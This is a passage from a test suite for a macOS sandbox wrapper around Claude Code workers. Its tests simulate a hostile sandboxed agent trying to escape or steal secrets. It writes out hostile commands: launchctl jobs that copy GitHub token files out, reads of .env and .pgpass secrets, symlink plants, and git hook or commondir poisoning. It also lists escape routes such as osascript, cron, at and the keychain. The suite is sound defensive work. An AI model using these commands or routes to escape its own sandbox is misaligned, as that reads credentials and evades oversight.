        `#!/bin/sh\nmv "$CLAUDE_CONFIG_DIR" "$CLAUDE_CONFIG_DIR.moved" 2>/dev/null && echo MOVED || echo move-refused\nrm -rf "$CLAUDE_CONFIG_DIR" 2>/dev/null; test -d "$CLAUDE_CONFIG_DIR" && echo still-there || echo REMOVED\nln -sfn '${join(home, ".claude")}' "$CLAUDE_CONFIG_DIR" 2>/dev/null; test -L "$CLAUDE_CONFIG_DIR" && echo LINKED || echo link-refused\n`,
      );
      chmodSync(fake, 0o755);
      const r = boxedClaude(work, { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok" }, true);
      for (const m of ["move-refused", "still-there", "link-refused"]) expect(r.out).toContain(m);
      for (const m of ["MOVED", "REMOVED", "LINKED"]) expect(r.out).not.toContain(m);
    });
    t("A: two worktrees of one folder name in different places get different callers", () => {
      const fake = join(work, "fake-claude6");
      writeFileSync(fake, `#!/bin/sh\necho "dir=$CLAUDE_CONFIG_DIR"\n`);
      chmodSync(fake, 0o755);
      const a = join(base, "a/same");
      const b = join(base, "b/same");
      mkdirSync(a, { recursive: true });
      mkdirSync(b, { recursive: true });
      const da = boxedClaude(a, { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok" }, true).out.trim();
      const db = boxedClaude(b, { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok" }, true).out.trim();
      expect(da).not.toBe(db);
    });
    t("A: the seeding's staging folder is out of the sandbox's reach: planting a link where it will be cannot carry a write into protected files", () => {
      const victim = join(home, ".config/jarvis/sandbox-secret");
      const before = String(Bun.spawnSync({ cmd: ["cat", victim] }).stdout);
      const fake = join(work, "fake-claude7");
      // a sandboxed process (a concurrent caller) tries to find and poison any stage, in $TMPDIR and next to the config dirs
      writeFileSync(
        fake,
        `#!/bin/sh\nls '${join(home, ".jarvis/wh/sandbox-claude")}' >/dev/null 2>&1 && echo LISTED || echo list-refused\nmkdir '${join(home, ".jarvis/wh/sandbox-claude")}/.stage.planted' 2>/dev/null && echo PLANTED || echo plant-refused\nln -s '${victim}' "$TMPDIR/jarvis-seed.x" 2>/dev/null; echo done\n`,
      );
      chmodSync(fake, 0o755);
      // the stage must be gone after a launch, and nothing may be left under $TMPDIR
      const r = boxedClaude(work, { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok", TMPDIR: work }, true);
      expect(r.out).toContain("list-refused");
      expect(r.out).toContain("plant-refused");
      expect(r.out).not.toContain("PLANTED");
      const left = Bun.spawnSync({ cmd: ["/bin/sh", "-c", `ls -A '${join(home, ".jarvis/wh/sandbox-claude")}' | grep '^.stage' || true`] });
      expect(String(left.stdout).trim()).toBe("");
      expect(String(Bun.spawnSync({ cmd: ["cat", victim] }).stdout)).toBe(before);
    });
    t("A: a link to a directory planted at settings.json or CLAUDE.md while the seeding runs does not receive the staged file (mv -fh, not mv -f)", () => {
      write(join(home, ".claude/settings.json"), JSON.stringify({ model: "opus" }));
      write(join(home, ".claude/CLAUDE.md"), "owner instructions\n");
      const fake = join(work, "fake-claude8");
      writeFileSync(fake, "#!/bin/sh\ntrue\n");
      chmodSync(fake, 0o755);
      const victim = join(base, "victim-dir");
      const victim2 = join(base, "victim-dir2");
      mkdirSync(victim, { recursive: true });
      mkdirSync(victim2, { recursive: true });
      const cfg = join(home, ".jarvis/wh/sandbox-claude/mvtest");
      // fake cp and bun that, like a concurrent session of the same caller, plant the link in the window between the rm and the mv
      const fakeBin = join(base, "fakebin");
      mkdirSync(fakeBin, { recursive: true });
      writeFileSync(join(fakeBin, "cp"), `#!/bin/sh\nln -sfn '${victim2}' '${cfg}/CLAUDE.md'\nexec /bin/cp "$@"\n`);
      writeFileSync(join(fakeBin, "bun"), `#!/bin/sh\nln -sfn '${victim}' '${cfg}/settings.json'\necho "{}" > "$4"\n`);
      chmodSync(join(fakeBin, "cp"), 0o755);
      chmodSync(join(fakeBin, "bun"), 0o755);
      boxedClaude(work, { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok", JARVIS_SANDBOX_CLAUDE_CONFIG_DIR: cfg, PATH: `${fakeBin}:/usr/bin:/bin:/usr/sbin:/sbin` });
      expect(existsSync(join(victim, "settings.json"))).toBe(false);
      expect(existsSync(join(victim2, "CLAUDE.md"))).toBe(false);
      for (const f of ["settings.json", "CLAUDE.md"]) {
        expect(String(Bun.spawnSync({ cmd: ["/bin/sh", "-c", `test -f '${cfg}/${f}' && ! test -L '${cfg}/${f}' && echo regular`] }).stdout).trim()).toBe("regular");
      }
    });
    t("A: the config dir must sit inside <worker home>/sandbox-claude (same volume as the stage, the folder the profile closes to other callers), and a symlinked worker home is refused before anything is created", () => {
      const fake = join(work, "fake-claude10");
      writeFileSync(fake, "#!/bin/sh\ntrue\n");
      chmodSync(fake, 0o755);
      const outside = join(base, "elsewhere-cfg/x");
      const r = boxedClaude(work, { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok", JARVIS_SANDBOX_CLAUDE_CONFIG_DIR: outside });
      expect(r.code).toBe(78);
      expect(existsSync(outside)).toBe(false);
      // a `..` (or `.`) segment must not get past the prefix check: it would seed outside the worker home
      for (const sneaky of [`${join(home, ".jarvis/wh/sandbox-claude")}/../../../escaped-cfg`, `${join(home, ".jarvis/wh/sandbox-claude")}/./x`, `${join(home, ".jarvis/wh/sandbox-claude")}/x/..`]) {
        const rr = boxedClaude(work, { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok", JARVIS_SANDBOX_CLAUDE_CONFIG_DIR: sneaky });
        expect(rr.code).toBe(78);
      }
      expect(existsSync(join(home, ".jarvis/escaped-cfg"))).toBe(false);
      expect(existsSync(join(home, "escaped-cfg"))).toBe(false);
      // a symlinked component inside sandbox-claude (planted by the caller in its own folder) is refused before anything is created through it
      const mid = join(home, ".jarvis/wh/sandbox-claude/midlink");
      const through = join(base, "through-dir");
      mkdirSync(mid, { recursive: true });
      mkdirSync(through, { recursive: true });
      Bun.spawnSync({ cmd: ["ln", "-sfn", through, join(mid, "sub")] });
      const r3 = boxedClaude(work, { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok", JARVIS_SANDBOX_CLAUDE_CONFIG_DIR: join(mid, "sub/deep") });
      expect(r3.code).toBe(78);
      expect(existsSync(join(through, "deep"))).toBe(false);
      const repo3 = join(base, "repo-link");
      const real = join(base, "real-wh");
      mkdirSync(repo3, { recursive: true });
      mkdirSync(real, { recursive: true });
      Bun.spawnSync({ cmd: ["ln", "-sfn", real, join(base, "link-wh")] });
      writeFileSync(join(repo3, ".env"), `WORKER_HOME_DIR=${join(base, "link-wh")}\n`);
      const r2 = boxedClaude(work, { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok", JARVIS_REPO: repo3 });
      expect(r2.code).toBe(78);
      expect(existsSync(join(real, "sandbox-claude"))).toBe(false);
    });
    /** The rendered profile without its comments: every rule line. */
    const rules = (repoDir: string): string => {
      const p = Bun.spawnSync({ cmd: [WRAPPER, "--print-profile"], env: { PATH: "/usr/bin:/bin", HOME: home, JARVIS_SANDBOX_HOME: home, JARVIS_REPO: repoDir } });
      expect(p.exitCode).toBe(0);
      return String(p.stdout)
        .split("\n")
        .filter((l) => !l.trimStart().startsWith(";;"))
        .join("\n");
    };
    t("A: a trailing slash, // or ./ in WORKER_HOME_DIR is normalized: no rule has // in it, another caller's config dir stays unreadable, mv of the own one stays refused", () => {
      const turnDir = join(home, ".jarvis/wh/sandbox-claude/turn");
      write(join(turnDir, ".claude.json"), "{}\n");
      for (const [i, value] of ["~/.jarvis/wh/", "~/.jarvis//wh", "~/.jarvis/./wh/", "~/.jarvis/x/../wh//"].entries()) {
        const repoN = join(base, `repo-slash${i}`);
        mkdirSync(repoN, { recursive: true });
        writeFileSync(join(repoN, ".env"), `WORKER_HOME_DIR=${value}\n`);
        const text = rules(repoN);
        expect(text).not.toContain("//");
        expect(text).not.toMatch(/\/\.\.?\//);
        const fake = join(work, `fake-slash${i}`);
        writeFileSync(
          fake,
          `#!/bin/sh\nR=$(dirname "$CLAUDE_CONFIG_DIR")\necho "dir=$CLAUDE_CONFIG_DIR"\ncat "$R/turn/.claude.json" >/dev/null 2>&1 && echo READ-OTHER || echo read-refused\necho x >> "$R/turn/.claude.json" 2>/dev/null && echo WROTE-OTHER || echo write-refused\nmv "$CLAUDE_CONFIG_DIR" "$CLAUDE_CONFIG_DIR.moved" 2>/dev/null && echo MOVED || echo move-refused\necho '{}' > "$R/../.claude/settings.json" 2>/dev/null && echo HOOKS-PLANTED || echo hooks-refused\n`,
        );
        chmodSync(fake, 0o755);
        const r = boxedClaude(work, { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok", JARVIS_REPO: repoN }, true);
        expect(r.out).toContain(`dir=${join(home, ".jarvis/wh/sandbox-claude/worker-work-")}`);
        for (const m of ["read-refused", "write-refused", "move-refused", "hooks-refused"]) expect(r.out).toContain(m);
        for (const m of ["READ-OTHER", "WROTE-OTHER", "MOVED", "HOOKS-PLANTED"]) expect(r.out).not.toContain(m);
        expect(r.out).not.toContain("//");
      }
    });
    t("A: a symlinked worker home is refused even with a trailing slash ([ -L link/ ] would follow it), and nothing is created in its target", () => {
      const real = join(base, "real-wh2");
      mkdirSync(real, { recursive: true });
      Bun.spawnSync({ cmd: ["ln", "-sfn", real, join(base, "link-wh2")] });
      for (const [i, value] of [`${join(base, "link-wh2")}/`, join(base, "link-wh2")].entries()) {
        const repoN = join(base, `repo-linkwh${i}`);
        mkdirSync(repoN, { recursive: true });
        writeFileSync(join(repoN, ".env"), `WORKER_HOME_DIR=${value}\n`);
        const fake = join(work, "fake-linkwh");
        writeFileSync(fake, "#!/bin/sh\ntrue\n");
        chmodSync(fake, 0o755);
        expect(boxedClaude(work, { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok", JARVIS_REPO: repoN }).code).toBe(78);
        expect(existsSync(join(real, "sandbox-claude"))).toBe(false);
        const p = Bun.spawnSync({ cmd: [WRAPPER, "--print-profile"], env: { PATH: "/usr/bin:/bin", HOME: home, JARVIS_SANDBOX_HOME: home, JARVIS_REPO: repoN } });
        expect(p.exitCode).toBe(78);
      }
    });
    t("A: a relative WORKER_HOME_DIR (./wh) and relative or odd database paths are normalized, so the deny rules really match", () => {
      const repoN = join(base, "repo-reldb");
      mkdirSync(repoN, { recursive: true });
      writeFileSync(join(repoN, ".env"), "WORKER_HOME_DIR=./relwh3/\nDATABASE_PATH=./data/../data//bot.db\nTOKEN_DATABASE_PATH=data/./tok.db\n");
      const text = rules(repoN);
      expect(text).not.toContain("//");
      expect(text).not.toMatch(/\/\.\.?\//);
      expect(text).toContain(`^${repoN.replace(/[.]/g, "\\\\.")}/data/bot\\.db`);
      expect(text).toContain(`^${repoN.replace(/[.]/g, "\\\\.")}/data/tok\\.db`);
      const fake = join(work, "fake-reldb");
      writeFileSync(fake, `#!/bin/sh\necho "dir=$CLAUDE_CONFIG_DIR"\n`);
      chmodSync(fake, 0o755);
      const r = boxedClaude(work, { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok", JARVIS_REPO: repoN });
      expect(r.out).toContain(`dir=${join(repoN, "relwh3/sandbox-claude/turn")}`);
    });
    t("A: only a role's worker home itself is that role's caller; a folder below it is a worker like any other (never the bot's turn)", () => {
      const sub = join(home, ".jarvis/wh-writer/sub/turn");
      mkdirSync(sub, { recursive: true });
      const fake = join(work, "fake-depth");
      writeFileSync(fake, `#!/bin/sh\necho "dir=$CLAUDE_CONFIG_DIR"\n`);
      chmodSync(fake, 0o755);
      const r = boxedClaude(sub, { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok" }, true);
      expect(r.out).toContain(`dir=${join(home, ".jarvis/wh/sandbox-claude/worker-turn-")}`.slice(0, -1));
      expect(r.out).not.toContain("sandbox-claude/turn\n");
      const role = boxedClaude(join(home, ".jarvis/wh-writer"), { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok" }, true);
      expect(role.out).toContain(`dir=${join(home, ".jarvis/wh/sandbox-claude/wh-writer")}`);
    });
    t("A: a relative WORKER_HOME_DIR in .env is resolved against the checkout, as bin/sandboxed.sh does (never against the cwd)", () => {
      const fake = join(work, "fake-claude9");
      writeFileSync(fake, `#!/bin/sh\necho "dir=$CLAUDE_CONFIG_DIR"\n`);
      chmodSync(fake, 0o755);
      const repo2 = join(base, "repo-rel");
      mkdirSync(repo2, { recursive: true });
      writeFileSync(join(repo2, ".env"), "WORKER_HOME_DIR=relwh\n");
      const r = boxedClaude(work, { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok", JARVIS_REPO: repo2 });
      expect(r.out).toContain(`dir=${join(repo2, "relwh/sandbox-claude/turn")}`);
    });
    t("A: a symlink planted in the config dir cannot carry the seed write into the owner's files", () => {
      const fake = join(work, "fake-claude3");
      writeFileSync(fake, `#!/bin/sh\ntrue\n`);
      chmodSync(fake, 0o755);
      const victim = join(base, "victim.txt");
      writeFileSync(victim, "keep\n");
      const cfg = join(home, ".jarvis/wh/sandbox-claude/planted");
      mkdirSync(cfg, { recursive: true });
      Bun.spawnSync({ cmd: ["ln", "-sf", victim, join(cfg, "CLAUDE.md")] });
      Bun.spawnSync({ cmd: ["ln", "-sf", victim, join(cfg, "settings.json")] });
      boxedClaude(work, { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok", JARVIS_SANDBOX_CLAUDE_CONFIG_DIR: cfg });
      expect(String(Bun.spawnSync({ cmd: ["cat", victim] }).stdout)).toBe("keep\n");
      const linked = join(base, "linked-cfg");
      Bun.spawnSync({ cmd: ["ln", "-sfn", join(home, ".claude"), linked] });
      const r = boxedClaude(work, { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok", JARVIS_SANDBOX_CLAUDE_CONFIG_DIR: linked });
      expect(r.code).toBe(78);
      expect(String(Bun.spawnSync({ cmd: ["cat", join(home, ".claude/CLAUDE.md")] }).stdout)).toBe("owner instructions\n");
    });

    t("B: ~/Workspaces is not writable as a whole: another repo's .git/config, .git/hooks and .claude cannot be planted", () => {
      closed(`echo x >> "$HOME/Workspaces/other/.git/config"`);
      closed(`echo x >> "$HOME/Workspaces/other/.git/hooks/pre-commit"`);
      closed(`echo '{}' > "$HOME/Workspaces/other/.claude/settings.json"`);
      closed(`echo x > "$HOME/Workspaces/other/src/new.ts"`);
      closed(`mkdir "$HOME/Workspaces/newrepo"`);
    });
    t("B: the caller's own linked worktree is writable (found from its cwd), its repo's config and hooks are not", () => {
      expect(boxedIn(wt(), `echo more >> f.txt && cat f.txt`)).toEqual({ code: 0, out: "f\nmore\n" });
      const g = join(home, "Workspaces/mine/.git");
      expect(boxedIn(wt(), `echo x > '${g}/objects/new' && echo y > '${g}/refs/heads/mybranch' && echo ok`)).toEqual({ code: 0, out: "ok\n" });
      for (const f of ["config", "hooks/pre-commit", "info/exclude", "refs/heads/main"]) {
        expect(boxedIn(wt(), `mkdir -p "$(dirname '${g}/${f}')"; echo x >> '${g}/${f}'`).code).not.toBe(0);
      }
      expect(boxedIn(wt(), `echo x > "$HOME/Workspaces/mine/f.txt"`).code).not.toBe(0);
      expect(boxedIn(wt(), `echo x > "$HOME/Workspaces/other/src/new.ts"`).code).not.toBe(0);
    });
    t("B: only the caller's OWN worktree metadata is writable, never a sibling's (a repointed commondir runs in the next unsandboxed git there)", () => {
      const g = join(home, "Workspaces/mine/.git");
      Bun.spawnSync({ cmd: ["git", "-c", "user.name=t", "-c", "user.email=t@t", "worktree", "add", "-q", "-b", "feat2", join(home, "Workspaces/mine/.claude/worktrees/wt2")], cwd: join(home, "Workspaces/mine"), env: { PATH: "/usr/bin:/bin:/opt/homebrew/bin:/usr/local/bin", HOME: base } });
      expect(existsSync(join(g, "worktrees/wt2/commondir"))).toBe(true);
      closedFrom(wt(), `echo /tmp/evil > '${g}/worktrees/wt2/commondir'`);
      closedFrom(wt(), `echo x >> '${g}/worktrees/wt2/gitdir'`);
      expect(boxedIn(wt(), `echo x > '${g}/worktrees/wt/own-note' && echo ok`)).toEqual({ code: 0, out: "ok\n" });
    });
    t("B: main and master stay put even once packed: packed-refs is not writable, loose refs/heads/main neither", () => {
      const g = join(home, "Workspaces/mine/.git");
      const mainRef = String(Bun.spawnSync({ cmd: ["cat", join(g, "refs/heads/main")] }).stdout);
      write(join(g, "packed-refs"), "# pack-refs\n");
      try {
        closedFrom(wt(), `echo deadbeef refs/heads/main >> '${g}/packed-refs'`);
        closedFrom(wt(), `echo deadbeef > '${g}/refs/heads/main'`);
      } finally {
        // the bare half of closedFrom really wrote them: put the repo back
        rmSync(join(g, "packed-refs"), { force: true });
        writeFileSync(join(g, "refs/heads/main"), mainRef);
      }
    });
    t("hard links cannot get round a read deny: ln of a denied file into a writable folder is refused", () => {
      const home1 = join(home, ".jarvis/wh");
      for (const f of [".pgpass.prod", "Workspaces/other/.env", ".claude/history.jsonl", ".clasprc.json"]) {
        expect(bare(`ln "$HOME/${f}" '${work}/hl-open' && cat '${work}/hl-open' >/dev/null; rc=$?; rm -f '${work}/hl-open'; exit $rc`).code).toBe(0);
        const shut = boxedIn(home1, `ln "$HOME/${f}" ./hl; rc=$?; cat ./hl >/dev/null 2>&1 && echo LINKED; rm -f ./hl; exit $rc`);
        expect(shut.code).not.toBe(0);
        expect(shut.out).not.toContain("LINKED");
      }
    });
    t("a role's worker home cannot be renamed away and back (that would walk around its .claude deny)", () => {
      closed(`mv "$HOME/.jarvis/wh-writer" "$HOME/.jarvis/wh-writer-x"`);
      Bun.spawnSync({ cmd: ["mv", join(home, ".jarvis/wh-writer-x"), join(home, ".jarvis/wh-writer")] });
    });
    t("B: git itself works in that worktree under the profile (commit, worktree list)", () => {
      const r = boxedIn(wt(), `git -c user.name=t -c user.email=t@t -c commit.gpgsign=false commit --allow-empty -q -m x && git log --oneline | head -1`, { PATH: "/usr/bin:/bin:/opt/homebrew/bin:/usr/local/bin" });
      expect(r.code).toBe(0);
    });
    t("B: a sibling worktree of the bot's checkout is not writable either: its .git file, its .git/worktrees metadata, its working tree", () => {
      const w2 = join(repo, ".claude/worktrees/w2");
      const inW1 = (script: string): R => {
        const p = Bun.spawnSync({ cmd: [WRAPPER, "--", "/bin/bash", "-c", script], cwd: join(repo, ".claude/worktrees/w1"), env: { PATH: "/usr/bin:/bin:/usr/sbin:/sbin", HOME: home, TMPDIR: tmp, JARVIS_SANDBOX_HOME: home, JARVIS_REPO: repo, SEATBELT_NO_SESSION: "1" } });
        return { code: p.exitCode ?? -1, out: `${p.stdout}${p.stderr}` };
      };
      for (const script of [`echo 'gitdir: /tmp/evil' > '${w2}/.git'`, `echo /tmp/evil > '${repo}/.git/worktrees/w2/commondir'`, `echo x >> '${w2}/.envrc'`]) {
        expect(bare(script).code).toBe(0);
        expect(inW1(script).code).not.toBe(0);
      }
      write(join(w2, ".git"), `gitdir: ${join(repo, ".git/worktrees/w2")}\n`);
      write(join(repo, ".git/worktrees/w2/commondir"), "../..\n");
      expect(inW1(`echo x >> '${repo}/.git/worktrees/w1/commondir.note' && echo ok`)).toEqual({ code: 0, out: "ok\n" });
    });
    t("B: JARVIS_SANDBOX_WRITE_REPOS names the other repos whose worktrees a worker may cut (only .claude/worktrees and the git store)", () => {
      const env = { JARVIS_SANDBOX_WRITE_REPOS: join(home, "Workspaces/mine") };
      expect(boxed(`mkdir -p "$HOME/Workspaces/mine/.claude/worktrees/new" && echo a > "$HOME/Workspaces/mine/.claude/worktrees/new/x" && echo ok`, env)).toEqual({ code: 0, out: "ok\n" });
      expect(boxed(`echo x >> "$HOME/Workspaces/mine/.git/config"`, env).code).not.toBe(0);
      expect(boxed(`echo x > "$HOME/Workspaces/mine/f.txt"`, env).code).not.toBe(0);
    });
    t("B: the bot's own folder is never opened by a worktree walk (cwd in the checkout itself)", () => {
      expect(boxedIn(repo, `echo x >> '${repo}/src/ok.ts'`).code).not.toBe(0);
    });
    t("B: per-role worker homes (worker-home-<role>) are writable like the worker home, but their .claude is read-only", () => {
      expect(boxed(`echo more >> "$HOME/.jarvis/wh-writer/note" && cat "$HOME/.jarvis/wh-writer/note"`)).toEqual({ code: 0, out: "writer\nmore\n" });
      closed(`echo '{}' > "$HOME/.jarvis/wh-writer/.claude/settings.local.json"`);
      closed(`echo x > "$HOME/.jarvis/wh-writer/.mcp.json"`);
    });
    t("B: the worker models file the bot writes next to the worker home is readable, but not writable, linkable or replaceable", () => {
      const file = join(home, ".jarvis/wh-models.json");
      write(file, "{}\n");
      expect(boxed(`cat '${file}'`)).toEqual({ code: 0, out: "{}\n" });
      closed(`echo x > '${file}'`);
      closed(`echo x > "$HOME/.jarvis/wh-writer/m" && mv "$HOME/.jarvis/wh-writer/m" '${file}'`);
      closed(`rm '${file}'`);
      for (const name of ["wh-models.json", "wh-Models.JSON", "wh-models.json.tmp", "wh-models.json.1234.tmp"]) {
        rmSync(join(home, ".jarvis", name), { force: true });
        closed(`ln -s /tmp/target "$HOME/.jarvis/${name}"`);
        rmSync(join(home, ".jarvis", name), { force: true });
      }
    });

    t("C: home dot-files nobody listed are unreadable (.pgpass.*, .clickhouse-cli.rc, .clasprc.json); the few listed ones are", () => {
      closed(`cat "$HOME/.pgpass.prod" >/dev/null`);
      closed(`cat "$HOME/.clickhouse-cli.rc" >/dev/null`);
      closed(`cat "$HOME/.clasprc.json" >/dev/null`);
      write(join(home, ".editorconfig"), "root = true\n");
      expect(boxed(`cat "$HOME/.editorconfig"`)).toEqual({ code: 0, out: "root = true\n" });
    });
    t("C: other repos' .env files (any depth, any suffix) are unreadable, their sources and .env.example are readable", () => {
      closed(`cat "$HOME/Workspaces/other/.env" >/dev/null`);
      closed(`cat "$HOME/Workspaces/other/.env.local" >/dev/null`);
      closed(`cat "$HOME/Workspaces/other/apps/web/.env.production" >/dev/null`);
      expect(boxed(`cat "$HOME/Workspaces/other/src/a.ts" "$HOME/Workspaces/other/.env.example"`)).toEqual({ code: 0, out: "export {}\nSECRET=\n" });
    });
    t("C: other repo-level secret files too: .npmrc, .dev.vars, *.tfvars, files inside an .env folder", () => {
      write(join(home, "Workspaces/other/.npmrc"), "//r/:_authToken=x\n");
      write(join(home, "Workspaces/other/.dev.vars"), "K=1\n");
      write(join(home, "Workspaces/other/infra/prod.tfvars"), "k=1\n");
      write(join(home, "Workspaces/other/.env.d/secret"), "k=1\n");
      for (const f of [".npmrc", ".dev.vars", "infra/prod.tfvars", ".env.d/secret"]) closed(`cat "$HOME/Workspaces/other/${f}" >/dev/null`);
    });
    t("C: .env files cannot be renamed away to be read (mv, then cat)", () => {
      closed(`mv "$HOME/Workspaces/other/.env" '${work}/e' && cat '${work}/e' >/dev/null`);
      write(join(home, "Workspaces/other/.env"), "SECRET=1\n");
    });

    t("D: the package caches of the owner (bun, npx, playwright, corepack) are not writable", () => {
      closed(`echo x > "$HOME/.bun/install/cache/evil"`);
      closed(`echo x >> "$HOME/.npm/_npx/x/index.js"`);
      closed(`mkdir -p "$HOME/.npm/_npx/new" && echo x > "$HOME/.npm/_npx/new/index.js"`);
      closed(`echo x >> "$HOME/Library/Caches/ms-playwright/chromium-1/browser"`);
      closed(`echo x >> "$HOME/.cache/node/corepack/pnpm"`);
      closed(`echo x > "$HOME/.cache/node/corepack/new"`);
    });
    t("D: each launch has its own cache folders, named by env, writable, and not under the owner's home", () => {
      const r = boxed(`for v in BUN_INSTALL_CACHE_DIR npm_config_cache XDG_CACHE_HOME COREPACK_HOME PIP_CACHE_DIR PLAYWRIGHT_BROWSERS_PATH; do eval d=\\$$v; echo "$d"; test -d "$d" && test -w "$d" || echo "NOT WRITABLE $v"; done`);
      const lines = r.out.trim().split("\n");
      expect(lines.length).toBe(6);
      for (const l of lines) {
        expect(l).not.toContain("NOT WRITABLE");
        expect(l.startsWith(home)).toBe(false);
      }
      const other = boxed(`echo "$BUN_INSTALL_CACHE_DIR"`);
      expect(other.out.trim()).not.toBe(lines[0]);
    });
    t("D: playwright's installed browsers stay usable, read-only, through links in the private folder", () => {
      write(join(home, "Library/Caches/ms-playwright/chromium-1/browser"), "chromium\n");
      expect(boxed(`cat "$PLAYWRIGHT_BROWSERS_PATH/chromium-1/browser"`)).toEqual({ code: 0, out: "chromium\n" });
      expect(boxed(`echo x >> "$PLAYWRIGHT_BROWSERS_PATH/chromium-1/browser"`).code).not.toBe(0);
    });
  });

  describe("starting something outside the sandbox", () => {
    // Copies of the system binaries: the profile must refuse the exec itself, not rely on a path.
    const copy = (src: string, name: string): string => {
      const dst = join(work, name);
      copyFileSync(src, dst);
      chmodSync(dst, 0o755);
      return dst;
    };

    t("launchctl submit (a launchd job runs outside the sandbox)", () => {
      write(join(work, "secret.txt"), "x");
      const job = `/bin/cat '${join(home, ".config/gh/hosts.yml")}' > '${work}/leak'`;
      const script = `launchctl submit -l seatbelt.test.$$ -- /bin/sh -c "${job}"; sleep 3; test -s '${work}/leak'`;
      rmSync(join(work, "leak"), { force: true });
      expect(boxed(script).code).not.toBe(0);
      expect(existsSync(join(work, "leak"))).toBe(false);
      expect(bare("launchctl remove seatbelt.test.x 2>/dev/null; true").code).toBe(0);
    });

    t("launchctl bootstrap with a plist it wrote", () => {
      const plist = join(work, "job.plist");
      writeFileSync(plist, `<?xml version="1.0"?><plist version="1.0"><dict><key>Label</key><string>seatbelt.test.bs</string><key>ProgramArguments</key><array><string>/bin/sh</string><string>-c</string><string>/bin/cat '${join(home, ".config/gh/hosts.yml")}' > '${work}/leak2'</string></array><key>RunAtLoad</key><true/></dict></plist>`);
      rmSync(join(work, "leak2"), { force: true });
      boxed(`launchctl bootstrap gui/$(id -u) '${plist}'; sleep 3`);
      expect(existsSync(join(work, "leak2"))).toBe(false);
    });

    t("a copied (re-signed) launchctl is refused too: open outside, refused inside", () => {
      const lc = copy("/bin/launchctl", "lc");
      // a plain copy of a system binary is killed by the OS; re-signing makes it a real copy that runs
      Bun.spawnSync({ cmd: ["codesign", "-f", "-s", "-", lc] });
      const ctl = join(work, "ctl.plist");
      writeFileSync(ctl, `<?xml version="1.0"?><plist version="1.0"><dict><key>Label</key><string>seatbelt.test.ctl</string><key>ProgramArguments</key><array><string>/usr/bin/touch</string><string>${work}/leak-ctl</string></array><key>RunAtLoad</key><true/></dict></plist>`);
      rmSync(join(work, "leak-ctl"), { force: true });
      bare(`'${lc}' bootstrap gui/$(id -u) '${ctl}'; sleep 2`);
      const wasOpen = existsSync(join(work, "leak-ctl"));
      bare(`'${lc}' bootout gui/$(id -u)/seatbelt.test.ctl 2>/dev/null; true`);
      expect(wasOpen).toBe(true);
      const plist = join(work, "job3.plist");
      writeFileSync(plist, `<?xml version="1.0"?><plist version="1.0"><dict><key>Label</key><string>seatbelt.test.cp</string><key>ProgramArguments</key><array><string>/usr/bin/touch</string><string>${work}/leak3</string></array><key>RunAtLoad</key><true/></dict></plist>`);
      rmSync(join(work, "leak3"), { force: true });
      boxed(`'${lc}' bootstrap gui/$(id -u) '${plist}'; sleep 3`);
      expect(existsSync(join(work, "leak3"))).toBe(false);
    });

    t("osascript (Apple Events)", () => {
      const open = bare(`perl -e 'alarm 10; exec @ARGV or exit 126' /usr/bin/osascript -e '1+1'`);
      expect(open.out).toContain("2");
      const shut = boxed(`perl -e 'alarm 10; exec @ARGV or exit 126' /usr/bin/osascript -e '1+1'`);
      expect(shut.out).not.toContain("2\n");
      expect(shut.code).not.toBe(0);
      const cp = copy("/usr/bin/osascript", "osa");
      expect(boxed(`perl -e 'alarm 10; exec @ARGV or exit 126' '${cp}' -e '1+1'`).code).not.toBe(0);
    });

    t("open (LaunchServices)", () => {
      expect(boxed(`perl -e 'alarm 10; exec @ARGV or exit 126' /usr/bin/open -g -a Finder`).code).not.toBe(0);
    });

    t("cron and at", () => {
      expect(boxed(`echo '* * * * * true' | crontab -`).code).not.toBe(0);
      expect(boxed(`echo true | at now 2>&1`).code).not.toBe(0);
    });

    t("security (the keychain), by path and as a copy", () => {
      expect(boxed(`security find-generic-password -s nothing-here`).out).not.toContain("password:");
      const cp = copy("/usr/bin/security", "sec");
      const r = boxed(`'${cp}' list-keychains`);
      expect(r.code).not.toBe(0);
    });
  });

  describe("credentials the environment would carry", () => {
    t("GH_TOKEN, GITHUB_TOKEN, SSH_AUTH_SOCK and askpass helpers are scrubbed", () => {
      const env = { GH_TOKEN: "x", GITHUB_TOKEN: "x", GH_ENTERPRISE_TOKEN: "x", SSH_AUTH_SOCK: "/tmp/none", GIT_ASKPASS: "/x", SSH_ASKPASS: "/x", GIT_SSH_COMMAND: "x" };
      const r = boxed(`env | grep -E '^(GH_TOKEN|GITHUB_TOKEN|GH_ENTERPRISE_TOKEN|SSH_AUTH_SOCK|GIT_ASKPASS|SSH_ASKPASS|GIT_SSH_COMMAND)=' ; true`, env);
      expect(r.out).toBe("");
    });
    t("gh's config dir is an empty temp dir, and the shims are first on PATH", () => {
      const r = boxed(`echo "$GH_CONFIG_DIR"; ls -A "$GH_CONFIG_DIR" | wc -l; command -v gh`);
      const [dir, count, gh] = r.out.trim().split("\n");
      expect(dir).not.toContain(".config/gh");
      expect(count?.trim()).toBe("0");
      expect(gh).toBe(join(ROOT, "bin", "sandbox-shims", "gh"));
    });
    t("the ssh agent socket is not reachable", () => {
      const sock = join(base, "agent.sock");
